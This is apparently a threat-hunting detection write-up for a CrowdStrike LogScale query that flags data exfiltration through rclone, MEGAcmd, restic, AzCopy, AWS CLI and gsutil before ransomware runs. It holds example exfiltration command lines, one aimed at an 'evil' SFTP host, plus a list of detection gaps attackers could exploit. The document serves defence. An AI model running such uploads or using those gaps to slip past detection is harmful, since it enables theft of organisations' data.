---
id: TH-CQL-0008
title: Cloud Sync Tool Exfiltration - rclone, MEGAcmd, restic, AzCopy, AWS CLI and gsutil Uploads
platform: cql
product: CrowdStrike Falcon LogScale
tactic: exfiltration
techniques:
  - T1567.002
status: experimental
severity: high
author: Nemesisatwork
date: 2026-12-20
data_sources:
  - ProcessRollup2
query_file: cloud-sync-tool-exfil.cql
---

# Cloud Sync Tool Exfiltration - rclone, MEGAcmd, restic, AzCopy, AWS CLI and gsutil Uploads

## Hypothesis
- **What is happening:** Before ransomware runs, operators upload what they plan to leak. MITRE lists rclone (Akira, Medusa, Indrik Spider, Storm-0501, MuddyWater to Wasabi), MEGA tools (Earth Lusca with megacmd), AzCopy (Storm-0501) and AWS S3 buckets (Scattered Spider) for this. They often rename rclone or drop it in `C:\Users\Public`, `C:\ProgramData`, `%TEMP%`, `/tmp` or `/dev/shm`, and pass the same handful of flags (`--transfers`, `--config`, `--ignore-existing`, `--max-age`, `--include ... -P`).
- **Why it blends in / why alerts miss it:** These are legitimate, signed or open-source sync and backup tools. The traffic goes to well-known cloud storage over HTTPS, and a renamed rclone has no tool name on disk. This hunt keys on command-line shape (a `copy`/`sync` subcommand plus a `name:path` remote plus rclone-only flags) as well as the image name, and keeps only uploads, not reads, listings or downloads.

## Telemetry & Data Sources
- **Platform / Schema:** CrowdStrike Falcon LogScale / Next-Gen SIEM (`#event_simpleName=ProcessRollup2`, `event_platform` `Win` or `Lin`).
- **Prerequisites:** Falcon sensor with `CommandLine`, `ImageFileName`, `ParentBaseFileName` and `GrandParentBaseFileName` collected.

## Query Logic
1. **Base Telemetry Scope:** Windows and Linux process starts whose `CommandLine` has a ` copy|copyto|sync|bisync|rsync|move|moveto|cp|mv|backup|create|rcat|mount ` token or the text `mega`.
2. **Environment Exclusions:** Drops allowlisted hosts (`backup_server_example`), rclone commands (also a renamed rclone, checked after the `Tool` label is set) whose last positional argument (the destination) is a sanctioned remote (`corp-backup:`, `approved-remote:`, also as a quoted path with spaces such as `"corp-backup:Daily Backups/HR"`; quoted option values after the destination such as `--log-file "C:\Program Files\..."` or `--filter "- *.tmp"` are skipped; a sanctioned remote used as the source does not count, and neither does a sanctioned name that is only an option value, such as `--log-file corp-backup:x`: the word before the destination must be a path, a `--flag=value` word, or a flag without a value: `-c`, `-n`, `-P`, `-q`, `-u`, `-v`, `--checksum`, `--create-empty-src-dirs`, `--dry-run`, `--fast-list`, `--progress`, `--quiet`, `--size-only`, `--update`, `--verbose`, `--delete-*`, `--ignore-*` or `--no-*`), and commands of any tool using an approved rclone config file by its full path (`--config "C:\Program Files\rclone\approved-rclone.conf"` or `--config /etc/rclone/approved-rclone.conf`; the same file name in another folder does not count) unless they also pass a connection-string remote (`:mega,user=...:`). The sanctioned destination does not count for other tools or for a command line with a restic repository (`-r sftp:...`) or `megatools put|copy`, because there the last word is just one more path (`restic -r sftp:u@evil:/r backup E:\fin corp-backup:x`). A first `case` sets `CiParent` to `true` when the parent or grandparent is a CI agent (`jenkins`, `buildkite-agent`, `gitlab-runner*`, `Agent.Worker`, GitHub Actions `Runner.Worker`), because CI jobs usually run the CLI through a shell.
3. **Modular Behavior Indicators:** Two helper `case` blocks first set `Remote` (an rclone `copy`, `copyto`, `sync`, `bisync`, `move`, `moveto`, `rcat` or `mount` subcommand followed by a `name:path` remote: name of 2+ characters that may start with a digit, quoted or not, colon not followed by `//` or by a bare port such as `host:443`; a digit-first path with more after it, such as `mega:2024/q1`, counts) and `AzSas` (an Azure Storage URL with a SAS). Then a `case` block (first match wins; events with no label are dropped) sets `Tool`:
   - `rclone`: `config create <name> mega|s3|ftp|sftp|webdav|pcloud`; or `Remote` when the image is `rclone*` or runs from a staging folder (below), or with any of `--config` (not for `argocd`, `devspace`, `lxc`, `incus` images), `--transfers`, `--checkers`, `--multi-thread-streams`, `--ignore-existing`, `--no-check-certificate`, `--auto-confirm`, `--max-age`, `--max-size`, `--min-age`, `--min-size`, `--max-transfer`, `--tpslimit`, `--no-traverse`, `--bwlimit`, `--fast-list`, `--include-from`/`--exclude-from`/`--files-from`, backend flags (`--s3-*`, `--mega-*`, `--drive-*`, `--b2-*`, `--sftp-*`, `--ftp-*`, `--webdav-*`, `--onedrive-*`, `--dropbox-*`), or with `--include`/`--exclude` plus `-P`/`--progress`. Single-letter "remotes" are drives (`C:`) and `http://` is a URL, so `cmd copy`, Robocopy and URLs do not match. A command line that runs `rsync` never sets `Remote` (rclone has no `rsync` subcommand), so rsync backup jobs next to a `mount` or `sync` are not read as rclone. For an `rclone*` image, connection-string remotes (`:mega:loot`, `":sftp,host=...:/x"`, `gdrive,shared_with_me:x`) and digit-only paths (`mega:2024`, `"mega:2024"`) also count. The backend in `config create` must be a whole word, so `docker config create app s3.json` does not match. `ls`, `lsd`, `version`, `about` and `config show` are never matched.
   - `MEGAcmd`: images `MEGAcmdServer`, `MEGAclient`, `MEGAcmdShell`, `mega-cmd-server`, `mega-cmd`; or `mega-put|login|sync|backup|export|webdav` (with or without `.bat`) in the command line, which catches the Windows `.bat` wrappers run by `cmd.exe` and the Linux shell wrappers; or megatools (`megaput`, `megacopy`, `megatools put|copy`).
   - `restic`: `backup` or `copy` (pushes existing snapshots) with `-r`/`--repo` (also `-rVALUE`) pointing at an external repository (`sftp:`, `rest:`, `s3:`, `b2:`, `azure:`, `gs:`, `rclone:`, `swift:`; a `gs://` URL after `-r` is a gsutil/gcloud recursive copy, not a restic repository). Local repositories (`-r /srv/repo`, `-r D:\restic`) do not match.
   - `AzCopy`: `copy`/`cp`/`sync` to a `*.blob|dfs|file.core.windows.net` (or `usgovcloudapi.net`, `chinacloudapi.cn`, optional `:port`) URL carrying a SAS (`sv=` anywhere in the query string, as in Microsoft's `?sp=rw&...&sv=...&sig=...` example). Dropped when the first path, after flags and the values of `--log-level`, `--include-pattern`/`--exclude-pattern`, `--include-path`/`--exclude-path`, `--from-to`, `--cap-mbps`, `--block-size-mb`, `--list-of-files` and `--overwrite`, is a URL (a download) or a CI agent started it.
   - `AWS CLI`: `s3 cp|sync|mv` with an `s3://` destination and a local or stdin (`-`) source. Dropped when the source is `s3://` or a CI agent started it.
   - `gsutil`: `gsutil ... cp|rsync|mv` with a `gs://` destination (including `cp -I`). Dropped when the source (after flags and a `-x`, `-L`, `-z`, `-j`, `-s` or `-a` value; matched case-sensitively, so the value-less `-Z`, `-J` and `-A` upload flags are not read as taking one) is `gs://` or a CI agent started it.
   A last `case` sets `Signal` to `<Tool> (Staging Path or Renamed)` when the image runs from `\Users\Public`, `\ProgramData`, `\AppData\Local\Temp`, `/tmp` or `/dev/shm`, or when an rclone, restic or AzCopy match comes from an image whose name does not contain the tool name and is not a shell, interpreter or launcher (`cmd`, `powershell`, `pwsh`, `sh`, `bash`, `dash`, `zsh`, `ksh`, `ssh`, `su`, `runuser`, `setsid`, `systemd-run`, `xargs`, `stdbuf`, `python*`, `sudo`, `doas`, `env`, `nice`, `ionice`, `timeout`, `nohup`, `flock`, `docker`, `podman`, `schtasks`) wrapping the real tool; a wrapper gets the plain tool label. A renamed rclone given one of those launcher names outside a staging folder gets only the plain label. Otherwise `Signal` is the tool name.
4. **Aggregation & Triage Output:** Groups by host, user and `Signal` with counts, first/last seen and up to ten parent, grandparent, image and command-line samples. Sorted by count with `limit=20000`, because the default of 200 rows would cut off the rarest groups.

### How to Adapt This Query
- **Sanctioned backups:** Replace `backup_server_example`, the remote names `corp-backup|approved-remote` and the two full paths of `approved-rclone.conf` with your own. Use only config folders that normal users cannot write to, so not a folder under `C:\ProgramData`. The remote and config allowlist is a command-line match, so keep the names specific. If a sanctioned job has another flag without a value directly before the destination, move the flag to the end of the command or add it to the flag list.
- **CI agents:** Edit the `jenkins|buildkite-agent|gitlab-runner[\w.-]*|Agent\.Worker|Runner\.Worker` list in both lines of the first `case`. Jenkins agents run as `java`; add `java` only if you also scope it to build hosts, since a compromised Java app server would otherwise be excluded. Azure Pipelines script steps may run through a task host (for example `node`) between `Agent.Worker` and the shell, making the agent the great-grandparent; check your telemetry and add the task host if CI uploads still show up.
- **Staging paths:** Add folders such as `\Windows\Temp`, `\PerfLogs` or `/var/tmp` to the staging-image `rclone` line and the first line of the last `case`.
- **rclone backends and flags:** Extend `mega|s3|ftp|sftp|webdav|pcloud` (for example `drive`, `dropbox`, `b2`) or the flag lists.
- **Known gaps:** restic repositories set via `RESTIC_REPOSITORY` or `--repository-file` are not on the command line. `aws s3api put-object`, `az storage blob upload`, `gcloud storage cp`, MEGAsync (GUI) and rclone `serve`/`rcd` are not covered. A remote with a single-letter name is indistinguishable from a drive, and a remote path made only of digits (`dst:2024`) looks like a port for non-`rclone` images. `aws s3` global options (`--endpoint-url`, `--profile`, `--region`) may sit between `s3` and the verb. An S3 download is recognised past `--region`, `--profile`, `--endpoint-url`, `--sse`, `--sse-kms-key-id`, `--storage-class`, `--acl`, `--include`, `--exclude`, `--expires`, `--content-type`, `--cache-control`, `--ca-bundle` and `--page-size` values; any other valued option before an `s3://` source still makes a download match. Cloud-to-cloud copies (`azcopy copy <victim SAS URL> <attacker SAS URL>`, `aws s3 cp s3://victim s3://attacker`) are dropped as downloads. A renamed rclone using only connection strings and no rclone-only flag is missed. The remote allowlist trusts the name on the command line: an intruder who names a remote `corp-backup` in their own config is dropped. So is a copy from a sanctioned remote with a flag between source and destination (`copy corp-backup:x -P mega:y`), because the destination is read as the value of that flag. A quoted option value of three or more words that ends in a sanctioned name (`--log-file="a b corp-backup:x"`), and a second `--config` after the approved one, are dropped too. So is a command that names the approved config only as the value of another flag (`--exclude --config=/etc/rclone/approved-rclone.conf`). `megatools` with its path in quotes (`"C:\Tools\megatools.exe" put ...`) normally gets no label, in any folder. A restic or megatools `copy` started from a staging folder can be labelled `rclone (Staging Path or Renamed)`.

## Triage & Investigation Steps
1. Read the command line: which remote or bucket, which local folders (file shares, `Documents`, database dumps), and filters like `--max-age` or `--include *.pdf` that show the operator chose data.
2. Check the image path and hash: a renamed or `\Users\Public` rclone is almost never IT. Look for the rclone config file (`--config` path, `%APPDATA%\rclone\rclone.conf`, `~/.config/rclone/rclone.conf`) to get the destination account.
3. Check the parent and grandparent and the user: an interactive admin session, RMM tool or PsExec service near other ransomware precursors (archive staging, Defender tampering, AD discovery) points to an intrusion.
4. Pivot to network events from the same process for the destination (`mega.nz`, `*.wasabisys.com`, `*.blob.core.windows.net`, `s3.amazonaws.com`) and the data volume, and to the same command line on other hosts.

## Known False Positives
- Sanctioned rclone, restic or AzCopy backup jobs not yet in the allowlists.
- Developers and cloud admins copying build output or logs to company buckets from their workstations.
- rclone installed by a package manager under `C:\ProgramData\chocolatey\` (labelled as staging path).
- Users running MEGAcmd for personal use where MEGA is allowed.
- rclone direction is not checked, so `rclone copy gdrive:x C:\local` (a download) also matches.
- `rclone mount` of a company remote, and DevOps CLIs not in the `--config` image exclusion that take `sync|copy <name>:<path> --config`.

## References
- MITRE ATT&CK T1567.002 Exfiltration to Cloud Storage: https://attack.mitre.org/techniques/T1567/002/
- MITRE ATT&CK Software S1040 Rclone: https://attack.mitre.org/software/S1040/
- rclone documentation (remote syntax, single-letter drive rule, global flags): https://rclone.org/docs/
- rclone global flags: https://rclone.org/flags/
- rclone filtering (`--include`, `--exclude`, `--max-age`): https://rclone.org/filtering/
- rclone config create: https://rclone.org/commands/rclone_config_create/
- MEGAcmd User Guide: https://github.com/meganz/MEGAcmd/blob/master/UserGuide.md
- AzCopy copy: https://github.com/Azure/azure-storage-azcopy/wiki/azcopy_copy
- Create a service SAS (SAS query parameters): https://learn.microsoft.com/en-us/rest/api/storageservices/create-service-sas
- AWS CLI s3 cp: https://docs.aws.amazon.com/cli/latest/reference/s3/cp.html
- gsutil cp: https://docs.cloud.google.com/storage/docs/gsutil/commands/cp
- restic repository types: https://restic.readthedocs.io/en/stable/030_preparing_a_new_repo.html
- restic backup: https://restic.readthedocs.io/en/stable/040_backup.html
- LogScale process lineage (GrandParentBaseFileName, format()): https://library.humio.com/kb/kb-shorthand-process-processlineage.html
- GitLab Runner on Windows (binary names): https://docs.gitlab.com/runner/install/windows/
- buildkite-agent start: https://buildkite.com/docs/agent/v3/cli/reference/start
